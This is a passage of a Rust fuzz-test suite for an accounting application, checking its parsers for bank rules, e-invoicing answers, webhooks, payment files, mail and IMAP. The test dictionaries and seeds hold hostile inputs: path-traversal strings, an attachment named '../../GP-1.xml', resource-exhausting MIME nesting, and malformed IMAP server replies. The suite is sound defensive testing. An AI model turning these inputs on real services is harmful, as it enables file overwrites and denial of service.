                    assert!(t.total_aed >= Decimal::ZERO || d.credit_note, "{t:?}");
                }
            }
        });
    }
}

mod bank_rules {
    use super::*;

    /// Bank rules as a member sends them (B079): whatever the body, a rule that passes the checks matches any line
    /// without panicking, and when it posts a line its parts are positive and add up to it, extreme amounts included.
    #[test]
    fn fuzz_bank_rules() {
        let s = seeds(&[
            r#"{"contains":"dewa","direction":"out","conditions":[{"field":"amount","op":"between","value":"99","to":"101"}],"account":"6200"}"#,
            r#"{"direction":"in","any":true,"conditions":[{"field":"counterparty","op":"starts_with","value":"STRIPE"},{"field":"text","op":"contains","value":"payout"}],"splits":[{"account":"4100"},{"account":"7100","percent":"2.5"}]}"#,
            r#"{"contains":"rent","splits":[{"account":"6100","percent":"70"},{"account":"6200","percent":"30"}],"priority":5}"#,
            r#"{"contains":"fee","splits":[{"account":"7100","amount":"50"},{"account":"6100"}],"account_ids":[]}"#,
        ]);
        const D: &[&[u8]] = &[
            b"\"percent\":",
            b"\"amount\":",
            b"\"between\"",
            b"\"79228162514264337593543950335\"",
            b"\"-0.001\"",
            b"\"100.00\"",
            b"\"splits\":[",
            b"\"conditions\":[",
            b"{",
            b"null",
        ];
        let chart: Vec<(String, String)> = crate::ledger::chart_of(&[]).into_iter().map(|a| (a.code, a.name)).collect();
        let amounts = [
            "0",
            "0.01",
            "-100.01",
            "1000000000000",
            "-79228162514264337593543950335",
            "79228162514264337593543950.33",
        ];
        fuzz("bank rules", s, D, nasty_texts(), 3000, move |b| {
            let Ok(mut r) = serde_json::from_slice::<crate::bank::RuleData>(b) else { return };
            if !crate::bank::rule_errors(&mut r, &chart, &[], &[]).0.is_empty() {
                return;
            }
            for a in amounts {
                let amount: Decimal = a.parse().unwrap();
                let _ = r.matches(&crate::bank::TxData::of(amount, &lossy(b)), uuid::Uuid::nil());
                if let Some(parts) = r.parts(amount) {
                    assert!(parts.iter().all(|p| p.amount > Decimal::ZERO));
                    assert_eq!(parts.iter().map(|p| p.amount).sum::<Decimal>(), amount.abs(), "{parts:?}");
                }
            }
        });
    }
}

// ---------------------------------------------------------------------------
// Open items at a cut-over (opening.rs)
// ---------------------------------------------------------------------------

mod opening_items {
    use super::*;

    /// Rows of a spreadsheet of open invoices and bills (`opening::clean`): nothing panics, and every row let through
    /// is a document the books can hold: dated by the cut-over, a positive amount in cents not above its total, a
    /// known currency with a positive rate.
    #[test]
    fn fuzz_opening_rows() {
        let s = seeds(&[
            r#"[{"number":"INV-1","date":"2026-12-01","due_date":"2027-01-01","contact":"Oasis","trn":"100765432100003","open":"1000","total":"1050.00"}]"#,
            r#"[{"number":"CN-1","date":"2026-11-30","contact":"Nile","currency":"usd","rate":"3.6725","open":"10.5","credit":true},{"number":"CN-1","date":"2026-11-30","contact":"Nile","open":"1"}]"#,
        ]);
        const D: &[&[u8]] = &[
            b"\"open\":",
            b"\"rate\":",
            b"\"total\":",
            b"\"0.001\"",
            b"\"-1\"",
            b"\"2026-12-32\"",
            b"\"XXX\"",
            b"null",
            b"[",
        ];
        let cutover = time::Date::from_calendar_date(2026, time::Month::December, 31).expect("a date");
        fuzz("opening rows", s, D, nasty_texts(), 3000, move |b| {
            let Ok(rows) = serde_json::from_slice::<Vec<crate::opening::Row>>(b) else { return };
            for kind in ["invoices", "bills"] {
                let mut e = crate::validate::Errors::default();
                for r in crate::opening::clean(cutover, kind, Some("included"), &rows, &mut e) {
                    assert!(r.date <= cutover && r.open > Decimal::ZERO && r.open <= r.total && r.rate > Decimal::ZERO);
                    assert!(r.open.normalize().scale() <= 2 && crate::validate::is_currency(&r.currency), "{r:?}");
                    let _ = r.aed();
                }
            }
        });
    }

    /// The payments of a restored sales document (`io::restored_payments`, a backup's untrusted rows): a card chargeback
    /// it lets through never takes back more than the Stripe receipts of its payment intent brought in.
    #[test]
    fn fuzz_restored_card_payments() {
        let s = seeds(&[
            r#"[{"id":"00000000-0000-0000-0000-000000000001","date":"2026-11-12","amount":"100","method":"54","reference":"pi_2","provider":"stripe"},{"id":"00000000-0000-0000-0000-000000000002","date":"2026-12-01","amount":"-100","method":"54","reference":"pi_2 · 1"}]"#,
            r#"[{"id":"00000000-0000-0000-0000-000000000001","date":"2026-11-12","amount":"60","method":"54","reference":"pi_2 · 9"},{"id":"00000000-0000-0000-0000-000000000002","date":"2026-12-01","amount":"-60.5","method":"54","reference":"pi_2"}]"#,
        ]);
        const D: &[&[u8]] =
            &[b"\"amount\":", b"\"-", b"\"pi_2", b" \xc2\xb7 ", b"\"stripe\"", b"\"cheque\":", b"null", b"0.001"];
        fuzz("restored card payments", s, D, nasty_texts(), 3000, |b| {
            let Ok(payments) = serde_json::from_slice::<Vec<crate::invoices::Payment>>(b) else { return };
            let mut doc = crate::invoices::InvoiceDoc::default();
            doc.input.kind = "invoice".into();
            doc.payments = payments;
            if crate::io::restored_payments(&doc, true, &[], None).is_err() {
                return;
            }
            let card = |p: &crate::invoices::Payment| {
                p.reference.as_deref().is_some_and(|r| r.trim_start().starts_with("pi_"))
                    && (p.provider.as_deref() == Some("stripe")
                        || p.reference.as_deref().is_some_and(|r| r.contains(" · ")))
            };
            let brought: Decimal =
                doc.payments.iter().filter(|p| p.amount > Decimal::ZERO && card(p)).map(|p| p.amount).sum();
            let back: Decimal = doc.payments.iter().filter(|p| p.amount < Decimal::ZERO).map(|p| -p.amount).sum();
            assert!(back <= brought, "{back} taken back of {brought}");
        });
    }
}

// ---------------------------------------------------------------------------
// Webhooks and tokens (passkeys: passkeys.rs)
// ---------------------------------------------------------------------------

mod asp_answers {
    use super::*;

    /// What an e-invoicing provider (or whatever answers in its place) sends back (asp.rs): the mapping to our state
    /// never panics and never records a status or a track outside our own words (docs/E-INVOICING.md).
    #[test]
    fn fuzz_asp_answers() {
        let s = seeds(&[
            r#"{"uuid":"a-1","status":"delivered","invoiceNumber":"INV-1","invoiceDate":"2027-01-05T00:00:00+00:00"}"#,
            r#"{"id":"01a0","status":"failed","reporting":{"status":"failed","settled":true,"ok":false},"exchange":{"status":"delivered","settled":true,"ok":true},"references":{"reporting_reference":"R1"},"errors":[{"message":"x"}]}"#,
            r#"{"document_id":"01a0","status":"processing","reporting_status":"processing","exchange_status":"not_required","is_duplicate":true}"#,
            r#"{"id":"B-1","status":"accepted","exchange_status":"accepted","reporting_status":"reported","reporting_reference":"FTA-9","message":"ok"}"#,
        ]);
        const D: &[&[u8]] = &[
            b"\"status\":",
            b"\"settled\":true",
            b"\"ok\":false",
            b"null",
            b"[",
            b"{",
            b"\"reported\"",
            b"\"delivered\"",
            b"\"exchange_status\":",
            b"\"reporting_reference\":",
        ];
        fuzz("asp answers", s, D, nasty_texts(), 3000, |b| {
            let Ok(v) = serde_json::from_slice::<Value>(b) else { return };
            for a in crate::asp::answers(&v) {
                assert!(["submitted", "accepted", "rejected", "failed"].contains(&a.status.as_str()), "{a:?}");
                let ex = ["pending", "delivered", "accepted", "rejected", "not_required"];
                assert!(a.exchange.as_ref().is_none_or(|t| ex.contains(&t.status.as_str())), "{a:?}");
                let rep = ["pending", "reported", "failed", "not_required"];
                assert!(a.reporting.as_ref().is_none_or(|t| rep.contains(&t.status.as_str())), "{a:?}");
                assert!(a.asp_ref.as_deref().is_none_or(|r| !r.trim().is_empty()), "{a:?}");
            }
        });
    }

    /// A provider's document reference becomes one segment of the next request's path (asp.rs `segment`): whatever
    /// the provider names, the request stays on that document's path, with no query or fragment of its own.
    #[test]
    fn fuzz_asp_references_in_paths() {
        let s = seeds(&["01a04248-1a27-7056-8aa2-1349eed4a5d9", "..", ".", "a/../b", "%2e%2e", "x?y#z", "B-1 2"]);
        const D: &[&[u8]] = &[b"..", b".", b"/", b"%2e", b"%2E", b"?", b"#", b"\\", b"%2f", b" "];
        fuzz("asp references", s, D, nasty_texts(), 3000, |b| {
            let r = String::from_utf8_lossy(b);
            let Ok(seg) = crate::asp::segment(&r) else { return };
            let url = url::Url::parse(&format!("https://asp.example/api/documents/{seg}/tdd")).unwrap();
            let path = url.path().strip_prefix("/api/documents/").and_then(|p| p.strip_suffix("/tdd"));
            assert!(path.is_some_and(|p| !p.is_empty() && !p.contains('/')), "{r:?} -> {url}");
            assert!(url.query().is_none() && url.fragment().is_none(), "{r:?} -> {url}");
        });
    }

    /// A-Cube's legal entity as it answers (asp.rs `registration_json`) and a signed PDF from UAE PASS (uaepass.rs
    /// `signs`): whatever arrives, what is shown is bounded and named, and nothing panics.
    #[test]
    fn fuzz_provider_registrations_and_signed_pdfs() {
        let s = seeds(&[
            r#"{"uuid":"le-1","tin":"1001234567","status":"Active","nameEn":"Falcon","vatTrn":"100123456700003","isEnabled":true,"enabledCapabilities":[{"key":"billing.invoice"}],"smpSyncAt":"2026-12-01T10:00:00+00:00"}"#,
            r#"{"status":null,"enabledCapabilities":{"key":1},"nameEn":"","vatTrn":12}"#,
            "%PDF-1.4\n1 0 obj\n<< /Type /Catalog >>\nendobj\n%%EOF\n/Sig",
            &String::from_utf8(crate::uaepass::pades::pades(SENT, "Khalid Nasser", "20261214093000Z")).unwrap(),
        ]);
        const SENT: &[u8] = b"%PDF-1.4\n%sent\n";
        const D: &[&[u8]] = &[
            b"\"key\":",
            b"null",
            b"[",
            b"{",
            b"\"nameEn\":",
            b"/Sig",
            b"%PDF",
            b"%%EOF",
            b"/ByteRange [0 ",
            b"3082",
            b"<",
            b">",
        ];
        let profile = crate::company::CompanyProfile {
            legal_name: "Falcon".into(),
            trn: Some("100123456700003".into()),
            vat_registered: true,
            ..Default::default()
        };
        fuzz("provider registrations", s, D, nasty_texts(), 3000, move |b| {
            if let Ok(v) = serde_json::from_slice::<Value>(b) {
                let r = crate::asp::registration_json(&v, &profile);
                assert!(r["capabilities"].as_array().is_some_and(|c| c.len() <= 50), "{r}");
                for k in ["id", "status", "name_en", "vat_trn", "smp_sync_at", "registry_sync_at"] {
                    assert!(r[k].as_str().is_none_or(|s| s.chars().count() <= 200), "{r}");
                }
                assert!(r["differs"].as_array().unwrap().iter().all(|d| d == "legal_name" || d == "trn"), "{r}");
            }
            let half = b.len() / 2;
            let _ = crate::uaepass::signs(&b[..half], b);
            if let Some(s) = crate::uaepass::signs(SENT, b) {
                assert!(
                    s.name.as_ref().is_none_or(|n| n.chars().count() <= 200 && !n.chars().any(char::is_control)),
                    "{s:?}"
                );
            }
        });
    }
}

mod hooks {
    use super::*;

    #[test]
    fn fuzz_webhook_payloads() {
        let s = seeds(&[
            r#"{"update_id":1,"message":{"chat":{"id":42,"type":"private"},"text":"**hi** <b>&"}}"#,
            r#"{"update_id":2,"callback_query":{"id":"x","data":"c:018f0000-0000-7000-8000-000000000000","message":{"chat":{"id":42}}}}"#,
            r#"{"entry":[{"changes":[{"value":{"metadata":{"phone_number_id":"1"},"messages":[{"id":"w1","from":"9715","text":{"body":"hi"}}]}}]}]}"#,
            r#"{"id":"evt_1","event":"document.completed","data":{"document_id":"01a02885-b49b-7e49-a972-f76ed024bf03","direction":"outgoing"}}"#,
            r#"{"eventId":"e1","eventType":"invoice.outbound","status":"accepted","invoiceUuid":"u1"}"#,
        ]);
        const D: &[&[u8]] =
            &[b"\"id\":", b"9223372036854775808", b"-1", b"null", b"[", b"{", b"**", b"<", b"&", b"\"private\""];
        fuzz("webhook payloads", s, D, nasty_texts(), 3000, |b| {
            if let Ok(v) = serde_json::from_slice::<Value>(b) {
                let _ = crate::messengers::telegram_chat(&v);
                let html = crate::messengers::telegram_html(v["message"]["text"].as_str().unwrap_or_default());
                // Only <b> tags of our own survive.
                let stripped = html.replace("<b>", "").replace("</b>", "");
                assert!(!stripped.contains('<') && !stripped.contains('>'), "{html}");
            }
            for provider in ["flick", "acube"] {
                if let Some(e) = crate::einvoices::hook_event(provider, b) {
                    assert!(!e.id.is_empty() && e.id.len() <= 100 && !e.document.is_empty() && e.document.len() <= 100);
                }
            }
            let _ = crate::einvoices::flick_signed("whsec_x", b, Some(&lossy(b)));
            let s = lossy(b);
            let _ = crate::messengers::telegram_html(&s);
            let _ = crate::calls::parse_key(&s);
            let _ = crate::integrations::parse_token("einv_", &s);
            let _ = crate::integrations::header_token(&s);
            let _ = crate::outreach::is_opt_out(&s);
        });
    }
}

// ---------------------------------------------------------------------------
// Files we write from stored data: ISO 20022 pain.001, bank CSV, XLSX
// ---------------------------------------------------------------------------

mod writers {
    use super::*;
    use crate::supplier_payments::{BatchData, CsvLayout, Debtor, Item};

    fn item(rng: &mut Rng, wild: bool) -> Item {
        let amount = Decimal::new(rng.below(1_000_000_000) as i64, 2);
        let mut t = |n: usize| rng.text(n);
        let (iban, bic, country) = if wild {
            (t(40), Some(t(12)), t(3))
        } else {
            ("AE070331234567890123456".into(), Some("EBILAEAD".into()), "AE".into())
        };
        Item {
            city: Some(t(45)),
            expense_id: uuid::Uuid::nil(),
            supplier_id: None,
            supplier_name: t(300),
            supplier_trn: Some(t(20)),
            country,
            iban,
            bic,
            email: Some(t(40)),
            bill_number: Some(t(40)),
            bill_date: t(12),
            end_to_end: t(40),
            amount,
            planned: None,
        }
    }

    /// The payment file is well-formed XML for any stored text, and every text comes back as it was sent
    /// (cut to its ISO length): nothing a supplier name holds can add an element or a second transfer.
    #[test]
    fn fuzz_pain001() {
        let n = iterations(1500);
        let mut rng = Rng::new(0x9a1_001);
        let started = Instant::now();
        for i in 0..n {
            let wild = rng.below(4) == 0;
            let items: Vec<Item> = (0..1 + rng.below(4)).map(|_| item(&mut rng, wild)).collect();
            let b = BatchData {
                execution_date: if wild { rng.text(12) } else { "2026-12-15".into() },
                currency: if wild { rng.text(4) } else { "AED".into() },
                items,
                ..Default::default()
            };
            let d = Debtor {
                name: rng.text(50),
                iban: if wild { rng.text(40) } else { "AE070331234567890123456".into() },
                bic: None,
            };
            let (number, company) = (rng.text(40), rng.text(200));
            let x = crate::supplier_payments::pain001(&number, time::OffsetDateTime::UNIX_EPOCH, &company, &d, &b);
            let doc = roxmltree::Document::parse(&x).unwrap_or_else(|e| panic!("pain.001 #{i} is not XML ({e}):\n{x}"));
            let txs = doc.descendants().filter(|n| n.has_tag_name("CdtTrfTxInf")).count();
            assert_eq!(
                txs,
                crate::supplier_payments::transfers(&b.items).len(),
                "#{i}: one transfer per supplier account"
            );
            let names: Vec<String> = doc
                .descendants()
                .filter(|n| n.has_tag_name("Cdtr"))
                .map(|n| {
                    n.children().find(|c| c.has_tag_name("Nm")).and_then(|c| c.text()).unwrap_or_default().to_string()
                })
                .collect();
            for (got, t) in names.iter().zip(crate::supplier_payments::transfers(&b.items)) {
                // Whitespace runs become one space, at most 140 characters, characters XML forbids dropped.
                let one = t.items[0].supplier_name.split_whitespace().collect::<Vec<_>>().join(" ");
                let want: String = one
                    .chars()
                    .take(140)
                    .filter(|c| {
                        (*c as u32 >= 0x20 || matches!(c, '\t' | '\n' | '\r')) && !matches!(c, '\u{fffe}' | '\u{ffff}')
                    })
                    .collect();
                assert_eq!(got.trim(), want.trim(), "#{i}");
            }
            let layout = CsvLayout::default();
            let csv = crate::supplier_payments::csv_file(&layout, &number, &company, &d, &b);
            assert_eq!(
                crate::bank::statement::rows(&csv).len(),
                1 + crate::supplier_payments::transfers(&b.items).len(),
                "#{i}: {csv}"
            );
        }
        eprintln!("pain001: {n} batches in {:.2?}", started.elapsed());
    }

    #[test]
    fn fuzz_xlsx_writer() {
        let n = iterations(500);
        let mut rng = Rng::new(0x715);
        let started = Instant::now();
        for i in 0..n {
            let cols = 1 + rng.below(40);
            let sheet = crate::io::Sheet {
                title: rng.text(80),
                note: rng.text(80),
                header: (0..cols).map(|_| rng.text(10)).collect(),
                numeric: (0..cols).map(|_| rng.below(2) == 0).collect(),
                rows: (0..rng.below(20)).map(|_| (0..cols).map(|_| rng.text(30)).collect()).collect(),
                strong: vec![0],
            };
            let bytes = crate::io::xlsx(&[sheet]);
            let mut z = zip::ZipArchive::new(std::io::Cursor::new(bytes)).expect("a zip");
            for k in 0..z.len() {
                let mut f = z.by_index(k).unwrap();
                let mut xml = String::new();
                std::io::Read::read_to_string(&mut f, &mut xml).unwrap();
                let name = f.name().unwrap().into_owned();
                if name.ends_with(".xml") || name.ends_with(".rels") {
                    roxmltree::Document::parse(&xml).unwrap_or_else(|e| panic!("#{i} {name} is not XML ({e})"));
                }
            }
        }
        eprintln!("xlsx writer: {n} workbooks in {:.2?}", started.elapsed());
    }
}

// ---------------------------------------------------------------------------
// Outreach: replies (MIME) and the IMAP conversation
// ---------------------------------------------------------------------------

mod mail {
    use super::*;
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    const REPLY: &str = "From: Aisha <aisha@oasis.ae>\r\nTo: ar@falcon.ae\r\nSubject: Re: Invoice INV-1\r\n\
        Message-ID: <r1@oasis.ae>\r\nIn-Reply-To: <outreach.1@falcon.ae>\r\nReferences: <outreach.0@falcon.ae> <outreach.1@falcon.ae>\r\n\
        MIME-Version: 1.0\r\nContent-Type: multipart/alternative; boundary=\"b1\"\r\n\r\n--b1\r\nContent-Type: text/plain; charset=utf-8\r\n\
        Content-Transfer-Encoding: quoted-printable\r\n\r\nPaid today, thanks=2E\r\n\r\nOn Mon, Dec 1 wrote:\r\n> Please pay\r\n--b1\r\n\
        Content-Type: text/html; charset=utf-8\r\nContent-Transfer-Encoding: base64\r\n\r\nPHA+UGFpZDwvcD4=\r\n--b1--\r\n";
    const BOUNCE: &str = "From: MAILER-DAEMON@mx.example\r\nSubject: Undelivered\r\nContent-Type: multipart/report; report-type=delivery-status; boundary=\"z\"\r\n\r\n\
        --z\r\nContent-Type: text/plain\r\n\r\n<outreach.9@falcon.ae> failed\r\n--z--\r\n";
    const DICT: &[&[u8]] = &[
        b"\r\n",
        b"\r\n\r\n",
        b"--b1",
        b"--b1--",
        b"Content-Type: multipart/mixed; boundary=\"b1\"\r\n",
        b"=?utf-8?B?",
        b"?=",
        b"=?utf-8?Q?=FF?=",
        b"Content-Transfer-Encoding: base64\r\n",
        b"Content-Transfer-Encoding: quoted-printable\r\n",
        b"=\r\n",
        b"<",
        b">",
        b"\t",
        b"Auto-Submitted: auto-replied\r\n",
        b"charset=\"utf-7\"",
    ];

    #[test]
    fn fuzz_outreach_mail() {
        let mut corpus = nasty_texts();
        corpus.push(
            format!(
                "Content-Type: multipart/mixed; boundary=\"a\"\r\n\r\n{}",
                "--a\r\nContent-Type: multipart/mixed; boundary=\"a\"\r\n\r\n".repeat(20_000)
            )
            .into_bytes(),
        );
        corpus.push(format!("Subject: {}\r\n\r\nx", "=?utf-8?B?QQ==?= ".repeat(50_000)).into_bytes());
        corpus.push(format!("References: {}\r\n\r\nx", "<a@b> ".repeat(100_000)).into_bytes());
        fuzz("outreach mail", seeds(&[REPLY, BOUNCE]), DICT, corpus, 2000, |b| {
            let Some(m) = mail_parser::MessageParser::default().parse(b) else { return };
            let text = crate::outreach::reply_text(&m);
            let _ = (
                crate::outreach::is_bounce(&m),
                crate::outreach::is_auto_reply(&m),
                crate::outreach::is_opt_out(&text),
            );
            let _ = crate::outreach::strip_quoted(&text);
            for h in [m.in_reply_to(), m.references()] {
                let _ = h.as_text_list();
            }
        });
    }

    const BILL: &str = "From: Gulf Paper <billing@gulfpaper.ae>\r\nSubject: Invoice GP-1\r\nMessage-ID: <b1@gulfpaper.ae>\r\n\
        MIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary=\"b1\"\r\n\r\n--b1\r\nContent-Type: text/plain\r\n\r\nAttached.\r\n\
        --b1\r\nContent-Type: application/pdf; name=\"GP-1.pdf\"\r\nContent-Disposition: attachment; filename=\"GP-1.pdf\"\r\n\
        Content-Transfer-Encoding: base64\r\n\r\nJVBERi0xLjcKJSVFT0YK\r\n--b1\r\nContent-Type: application/xml; name=\"GP-1.xml\"\r\n\
        Content-Disposition: attachment; filename=\"../../GP-1.xml\"\r\n\r\n<?xml version=\"1.0\"?><Invoice xmlns=\"urn:oasis:names:specification:ubl:schema:xsd:Invoice-2\"/>\r\n--b1--\r\n";

    /// B091: a message of the mailbox for bills, its attachments sorted by content (and a PDF's active content looked
    /// for): names stay base names, every kind is one the inbox takes or none.
    #[test]
    fn fuzz_bills_mail() {
        let mut corpus = nasty_texts();
        corpus.push(
            format!(
                "Content-Type: multipart/mixed; boundary=\"a\"\r\n\r\n{}",
                "--a\r\nContent-Disposition: attachment\r\n\r\nx\r\n".repeat(20_000)
            )
            .into_bytes(),
        );
        fuzz("bills mail", seeds(&[BILL, REPLY]), DICT, corpus, 2000, |b| {
            let Some(mail) = crate::bills_mailbox::parse_mail(b) else { return };
            assert!(mail.from.chars().count() <= 320, "{:?}", mail.from);
            for (name, kind, bytes) in &mail.parts {
                assert!(!name.contains('/') && !name.contains('\\') && name.chars().count() <= 200, "{name:?}");
                assert!(kind.is_none_or(|k| {
                    ["application/pdf", "image/png", "image/jpeg", "image/webp", "application/xml"].contains(&k)
                }));
                if *kind == Some("application/pdf") {
                    let _ = crate::recruit::pdf_active(bytes);
                }
            }
        });
    }

    /// A transcript of a well-behaved IMAP server for one fetch.
    fn transcript(message: &[u8]) -> Vec<u8> {
        let mut t = b"* OK IMAP4rev1 ready\r\nA001 OK LOGIN done\r\n* 3 EXISTS\r\n* OK [UIDVALIDITY 77] ok\r\nA002 OK [READ-WRITE] SELECT\r\n\
            * SEARCH 5 6\r\nA003 OK SEARCH\r\n"
            .to_vec();
        t.extend_from_slice(format!("* 1 FETCH (UID 5 BODY[]<0> {{{}}}\r\n", message.len()).as_bytes());
        t.extend_from_slice(message);
        t.extend_from_slice(b")\r\nA004 OK FETCH\r\n* 2 FETCH (UID 6 BODY[]<0> {5}\r\nhello)\r\nA005 OK FETCH\r\n* BYE\r\nA006 OK LOGOUT\r\n");
        t
    }

    /// The IMAP client against a hostile server: mutated transcripts end in an error or a bounded result.
    #[test]
    fn fuzz_outreach_imap() {
        const D: &[&[u8]] = &[
            b"{4294967295}\r\n",
            b"{18446744073709551616}\r\n",
            b"{}\r\n",
            b"{-1}\r\n",
            b"* SEARCH 99999999999999999999\r\n",
            b"A001 NO\r\n",
            b"A00",
            b"\r\n",
            b"* OK [UIDVALIDITY 18446744073709551615]\r\n",
            b" EXISTS\r\n",
            b"* ",
        ];
        let rt = tokio::runtime::Builder::new_current_thread().enable_all().build().unwrap();
        let settings = crate::outreach::MailboxSettings {
            host: "imap.test".into(),
            port: 993,
            username: "u".into(),
            password: Some("p".into()),
            folder: "INBOX".into(),
        };
        let mut corpus =
            vec![b"* OK\r\n".iter().copied().chain("\r\n".repeat(40_000).into_bytes()).collect::<Vec<u8>>()];
        corpus.push(b"* OK hi\r\n".iter().copied().chain(vec![b'x'; 200_000]).collect());
        let session = move |server_says: Vec<u8>| {
            rt.block_on(async {
                let (client, mut server) = tokio::io::duplex(1 << 16);
                let srv = tokio::spawn(async move {
                    let (mut rd, mut wr) = tokio::io::split(&mut server);
                    let drain = async {
                        let mut sink = [0u8; 1024];
                        while rd.read(&mut sink).await.is_ok_and(|n| n > 0) {}
                    };
                    let feed = async {
                        let _ = wr.write_all(&server_says).await;
                        let _ = wr.shutdown().await;
                    };
                    tokio::join!(drain, feed);
                });
                let r = tokio::time::timeout(
                    Duration::from_secs(5),
                    crate::outreach::imap_session(client, &settings, "p", None, 10),
                )
                .await
                .expect("the session ends on its own once the server stops");
                srv.abort();
                r.map(|f| f.messages.len())
            })
        };
        let seed = transcript(REPLY.as_bytes());
        assert_eq!(session(seed.clone()), Ok(2), "the seed conversation reads both messages");
        fuzz_with("outreach imap", vec![seed], D, corpus, 1500, Duration::from_secs(10), move |b| {
            if let Ok(n) = session(b.to_vec()) {
                assert!(n <= 10);
            }
        });
    }
}

// ---------------------------------------------------------------------------
// Exchange-rate feeds (central bank pages)
// ---------------------------------------------------------------------------

mod feeds {
    use super::*;

    #[test]
    fn fuzz_fx_feeds() {
        let cbuae = "<p>Last updated: 5 December 2026 4:00 PM</p><table><tr><td>1</td><td>US Dollar</td><td>3.6725</td></tr>\
            <tr><td>2</td><td>Euro</td><td>4.01</td></tr></table>";
        let ecb = "KEY,FREQ,CURRENCY,CURRENCY_DENOM,EXR_TYPE,EXR_SUFFIX,TIME_PERIOD,OBS_VALUE\n\
            EXR.D.USD.EUR.SP00.A,D,USD,EUR,SP00,A,2026-12-04,1.0812\nEXR.D.AED.EUR.SP00.A,D,AED,EUR,SP00,A,2026-12-04,3.97\n";
        const D: &[&[u8]] =
            &[b"<tr", b"<td", b"</td>", b"Last updated:", b",", b"\n", b"9999-12-31", b"1e308", b"December"];
        fuzz("fx feeds", seeds(&[cbuae, ecb]), D, nasty_texts(), 3000, |b| {
            let s = lossy(b);
            let _ = crate::fx::parse_cbuae(&s);
            let _ = crate::fx::parse_ecb(&s);
        });
    }
}

// ---------------------------------------------------------------------------
// A bank bridge's answer to an IBAN check (verification.rs, docs/BANK-CONNECTORS.md "IBAN verification")
// ---------------------------------------------------------------------------

mod iban_answers {
    use super::*;

    /// Whatever the bridge sends: kept only as an answer about the IBAN asked, with a result of the protocol and
    /// short one-line texts.
    #[test]
    fn fuzz_iban_answers() {
        let s = seeds(&[
            r#"{"iban":"AE070331234567890123456","valid":true,"result":"matched","account_title":"FalXXX TraXXX","bank_name":"Demo Bank","bic":"DEMOAEAD","reference":"R-20261214-1","checked_at":"2026-12-14T18:20:40.852997916Z"}"#,
            r#"{"iban":"AE070331234567890123456","valid":false,"result":"not_matched","checked_at":"2026-12-14T10:00:00Z","connection":"c2"}"#,
        ]);
        const D: &[&[u8]] = &[
            b"\"result\":",
            b"\"matched\"",
            b"\"not_matched\"",
            b"\"unknown\"",
            b"\"valid\":",
            b"null",
            b"\"iban\":",
            b"9999-12-31T23:59:59Z",
            b"\\n",
            b"\\u0000",
        ];
        fuzz("iban answers", s, D, nasty_texts(), 3000, |b| {
            let Ok(v) = serde_json::from_slice::<Value>(b) else { return };
            let Some(c) = crate::verification::IbanCheck::from_bridge(&v, "AE070331234567890123456") else { return };
            assert!(crate::verification::IBAN_RESULTS.contains(&c.result.as_str()), "{c:?}");
            assert_eq!(c.iban, "AE070331234567890123456");
            for t in [&c.account_title, &c.bank_name, &c.bic, &c.reference].into_iter().flatten() {
                assert!(!t.is_empty() && t.chars().count() <= 200 && !t.chars().any(char::is_control), "{c:?}");
            }
            assert!(time::OffsetDateTime::parse(&c.checked_at, &time::format_description::well_known::Rfc3339).is_ok());
        });
    }
}

// ---------------------------------------------------------------------------
// Bank bridge answers about payroll files and the ministry's worker list (docs/PAYROLL.md "Through the bank")
// ---------------------------------------------------------------------------

mod payroll_bank {
    use super::*;

    /// Whatever a bridge answers (the operator's, or a company's own), a file keeps our own words and bounded fields,
    /// and the worker list compares without panicking.
    #[test]
    fn fuzz_payroll_bank_answers() {
        let s = seeds(&[
            r#"{"status":"partial","reference":"ABCDEFGH23456789","records":[{"row":2,"status":"rejected","code":"INVALID_IBAN"}]}"#,
            r#"{"status":"processing","reference":"REF-1"}"#,
            r#"{"employees":[{"emirates_id":"784199012345671","unified_number":"61234567","active":true,"wage":"8000.00"},{"emirates_id":"784-1990","active":false}]}"#,
        ]);
        const D: &[&[u8]] = &[
            b"\"status\":",
            b"\"records\":[",
            b"\"row\":4294967296",
            b"\"row\":-1",
            b"\"wage\":\"1e30\"",
            b"\"active\":false",
            b"\"emirates_id\":null",
            b"\"completed\"",
            b"null",
            b"{",
        ];
        fuzz("payroll bank answers", s, D, nasty_texts(), 3000, |b| {
            let Ok(v) = serde_json::from_slice::<Value>(b) else { return };
            crate::payroll::bank::fuzz_answer(&v);
        });
    }
}

// ---------------------------------------------------------------------------
// The bank bridge's answers on direct debits (direct_debits.rs)
// ---------------------------------------------------------------------------

mod direct_debits {
    use super::*;

    /// Whatever the bridge answers on a collection or a mandate, a final status never changes, statuses stay within
    /// their sets, and what is kept of references, codes and dates is short and on one line.
    #[test]
    fn fuzz_direct_debit_answers() {
        let valid = json!({ "idempotency_key": "k1", "status": "paid", "reference": "COL-1", "processed_on": "2026-12-16",
                            "mandate_reference": "MDT-1", "reason": "INSUFFICIENT_FUNDS" });
        const D: &[&[u8]] = &[
            b"\"status\":\"bounced\"",
            b"\"status\":\"not_found\"",
            b"\"status\":\"active\"",
            b"\"status\":\"rejected\"",
            b"\"idempotency_key\":\"k1\"",
            b"\"reference\":",
            b"null",
            b"9999-12-31",
            b"[",
            b"]",
            b"{",
            b"}",
        ];
        let mut corpus = nasty_texts();
        corpus.push(
            format!("{{\"idempotency_key\":\"k1\",\"status\":\"paid\",\"reference\":\"{}\"}}", "R".repeat(100_000))
                .into_bytes(),
        );
        fuzz("direct debit answers", vec![valid.to_string().into_bytes()], D, corpus, 2000, |b| {
            let Ok(answer) = serde_json::from_slice::<Value>(b) else { return };
            for (first, waited) in [("unknown", true), ("pending", false), ("paid", true), ("bounced", false)] {
                let [(i, texts), (m, more)] = crate::direct_debits::after_answer(first, &answer, waited);
                assert!(["unknown", "not_sent", "pending", "paid", "bounced", "rejected"].contains(&i.as_str()), "{i}");
                assert!(
                    ["pending", "active", "rejected", "cancelled", "expired", "paid", "bounced", "unknown"]
                        .contains(&m.as_str())
                );
                if matches!(first, "paid" | "bounced") {
                    assert_eq!(i, first, "a final status stays");
                }
                for t in texts.iter().chain(&more).flatten() {
                    assert!(t.len() <= 64 && !t.chars().any(char::is_control), "{t}");
                }
            }
        });
    }
}

// ---------------------------------------------------------------------------
// Stripe balance transactions (the statement of the Stripe clearing account, B062)
// ---------------------------------------------------------------------------

mod stripe_balance {
    use super::*;

    /// Stripe's answer is the provider's word on money: a malformed or hostile page yields lines or none, never a
    /// panic, at most two lines (a transaction and its fee) per entry, with bounded text.
    #[test]
    fn fuzz_stripe_balance_transactions() {
        let page = r#"{"object":"list","has_more":false,"data":[
